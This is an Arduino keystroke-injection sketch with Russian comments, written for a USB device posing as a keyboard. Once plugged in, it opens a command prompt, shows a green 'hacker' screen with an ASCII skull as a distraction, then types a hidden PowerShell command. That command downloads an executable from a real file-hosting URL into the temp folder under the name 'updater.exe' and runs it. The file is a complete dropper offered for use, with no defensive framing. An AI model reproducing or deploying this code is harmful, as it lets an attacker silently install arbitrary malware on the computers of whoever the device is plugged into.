#include <Keyboard.h>

void setup() {
  Keyboard.begin();
  delay(3000);

  // --- Эффект 1: Открываем CMD и настраиваем внешний вид ---
  // Win+R
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  delay(500);
  Keyboard.releaseAll();
  delay(2000);

  // Запускаем CMD
  Keyboard.print("cmd");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(2000); // ждём загрузку CMD

  // Меняем цвет на зелёный текст на чёрном фоне
  Keyboard.print("color 0a");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(500);

  // Увеличиваем окно
  Keyboard.print("mode con: cols=120 lines=30");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(500);

  // Очищаем экран
  Keyboard.print("cls");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(500);

  // Выводим ASCII-арт (череп)
  Keyboard.print("echo                          .-.");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(100);
  Keyboard.print("echo                         | |");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(100);
  Keyboard.print("echo                .-. .-.   | | .-.");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(100);
  Keyboard.print("echo               |  `|  `   | |/ /");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(100);
  Keyboard.print("echo               |  | |     |   <");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(100);
  Keyboard.print("echo               |  | |     | |\\ \\");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(100);
  Keyboard.print("echo               `--' `--'  `-_-' `-'");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(300);

  // Выводим сообщение
  Keyboard.print("echo");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(100);
  Keyboard.print("echo   [!] INITIALIZING HACK SEQUENCE...");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();
  delay(1000);

  // Запускаем PowerShell скрытно с основной задачей
  Keyboard.print("start /B powershell -WindowStyle Hidden -Command \"$u='https://pixeldrain.com/api/file/gLrzX6K1'; $d=\\\"$env:temp\\updater.exe\\\"; (New-Object Net.WebClient).DownloadFile($u,$d); Start-Process $d\"");
  delay(200);
  Keyboard.press(KEY_RETURN);
  delay(200);
  Keyboard.releaseAll();

  // Можно оставить CMD открытым для наблюдения, либо закрыть
  // Если хотите закрыть CMD:
  // delay(3000);
  // Keyboard.print("exit");
  // delay(200);
  // Keyboard.press(KEY_RETURN);
  // delay(200);
  // Keyboard.releaseAll();

  Keyboard.end();
}

void loop() {}